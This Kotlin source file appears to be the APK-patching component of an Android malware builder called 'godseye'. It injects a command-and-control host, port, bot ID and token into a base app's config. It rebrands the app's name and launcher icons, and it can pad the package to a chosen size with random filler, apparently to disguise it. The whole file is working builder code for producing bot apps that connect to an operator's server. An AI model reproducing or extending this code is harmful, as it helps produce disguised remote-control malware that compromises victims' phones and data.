// language: Kotlin, file: ApkPatcher.kt
package com.godseye.generator

import java.io.File
import java.io.FileOutputStream
import java.io.OutputStream
import java.util.zip.CRC32
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

data class PatchSpec(
    val c2Host: String, val c2Port: Int, val botId: String,
    val genId: String, val tokenHash: String, val appLabel: String,
    val pkgName: String, val scheme: String, val iconSet: Map<String, ByteArray>,
    val targetSizeBytes: Long = 0L
)

object ApkPatcher {

    private const val ALIGN = 4096

    fun patch(baseApk: ByteArray, spec: PatchSpec, workDir: File): ByteArray {
        val cfg = """
            {"c2_host":"${spec.c2Host}","c2_port":${spec.c2Port},
             "bot_id":"${spec.botId}","gen_id":"${spec.genId}",
             "token_hash":"${spec.tokenHash}","scheme":"${spec.scheme}",
             "path":"/ws"}
        """.trimIndent().toByteArray()

        val out = File(workDir, "patched.apk").apply { delete() }
        val iconBuckets = spec.iconSet

        ZipInputStream(baseApk.inputStream()).use { zin ->
            val fout = FileOutputStream(out)
            val countingOut = CountingOutputStream(fout)
            val zout = ZipOutputStream(countingOut)
            
            var e = zin.nextEntry
            while (e != null) {
                val name = e.name
                var data = zin.readBytes()

                when {
                    name == "assets/config.json" -> data = cfg
                    name == "res/values/strings.xml" && spec.appLabel.isNotBlank() -> {
                        val txt = String(data, Charsets.UTF_8)
                        val re = Regex("""(<string name="app_name">)[^<]*(</string>)""")
                        data = re.replace(txt) {
                            "${it.groupValues[1]}${spec.appLabel}${it.groupValues[2]}"
                        }.toByteArray(Charsets.UTF_8)
                    }
                    name.endsWith(".png") -> {
                        val bucket = iconBuckets.keys.firstOrNull {
                            name.startsWith("$it/") && name.substringAfterLast('/').startsWith("ic_launcher")
                        }
                        if (bucket != null) data = iconBuckets[bucket]!!
                    }
                }

                val isStored = name == "resources.arsc"
                val isSo    = name.endsWith(".so")

                val entry = ZipEntry(name)
                if (isStored || isSo) {
                    entry.method = ZipEntry.STORED
                    entry.size   = data.size.toLong()
                    entry.crc    = crc32(data)

                    val headerLen = 30 + name.toByteArray(Charsets.UTF_8).size + 4
                    val currentOffset = countingOut.count
                    // Cast to Int here to fix the ByteArray mismatch
                    val paddingNeeded = ((ALIGN - ((currentOffset + headerLen) % ALIGN)) % ALIGN).toInt()
                    
                    if (paddingNeeded > 0) {
                        val extra = ByteArray(4 + paddingNeeded)
                        extra[0] = 0x35.toByte()
                        extra[1] = 0xD9.toByte()
                        extra[2] = paddingNeeded.toByte()
                        extra[3] = 0x00.toByte()
                        entry.extra = extra
                    }
                } else {
                    entry.method = ZipEntry.DEFLATED
                }

                zout.putNextEntry(entry)
                zout.write(data)
                zout.closeEntry()
                e = zin.nextEntry
            }

            if (spec.targetSizeBytes > 0L) {
                val current = countingOut.count
                val needed  = spec.targetSizeBytes - current - 1024L
                
                if (needed > 0L) {
                    val tempPad = File(workDir, "pad_temp.bin")
                    val crc = CRC32()
                    var state = System.nanoTime() or 1L
                    var remaining = needed
                    
                    FileOutputStream(tempPad).use { fos ->
                        val chunk = ByteArray(65536)
                        while (remaining > 0L) {
                            val toWrite = minOf(remaining, chunk.size.toLong()).toInt()
                            for (i in 0 until toWrite) {
                                state = state xor (state shl 13)
                                state = state xor (state ushr 7)
                                state = state xor (state shl 17)
                                chunk[i] = (state and 0xFF).toByte()
                            }
                            fos.write(chunk, 0, toWrite)
                            crc.update(chunk, 0, toWrite)
                            remaining -= toWrite
                        }
                    }

                    val padEntry = ZipEntry("assets/pad.bin")
                    padEntry.method = ZipEntry.STORED
                    padEntry.size   = needed
                    padEntry.crc    = crc.value

                    zout.putNextEntry(padEntry)
                    tempPad.inputStream().use { it.copyTo(zout) }
                    zout.closeEntry()
                    
                    tempPad.delete()
                }
            }
            
            zout.close()
        }

        return out.readBytes()
    }

    private fun crc32(b: ByteArray): Long {
        val c = CRC32(); c.update(b); return c.value
    }

    class CountingOutputStream(private val out: OutputStream) : OutputStream() {
        var count: Long = 0L
            private set

        override fun write(b: Int) {
            out.write(b)
            count++
        }

        override fun write(b: ByteArray, off: Int, len: Int) {
            out.write(b, off, len)
            count += len.toLong()
        }

        override fun close() {
            out.close()
        }
    }
}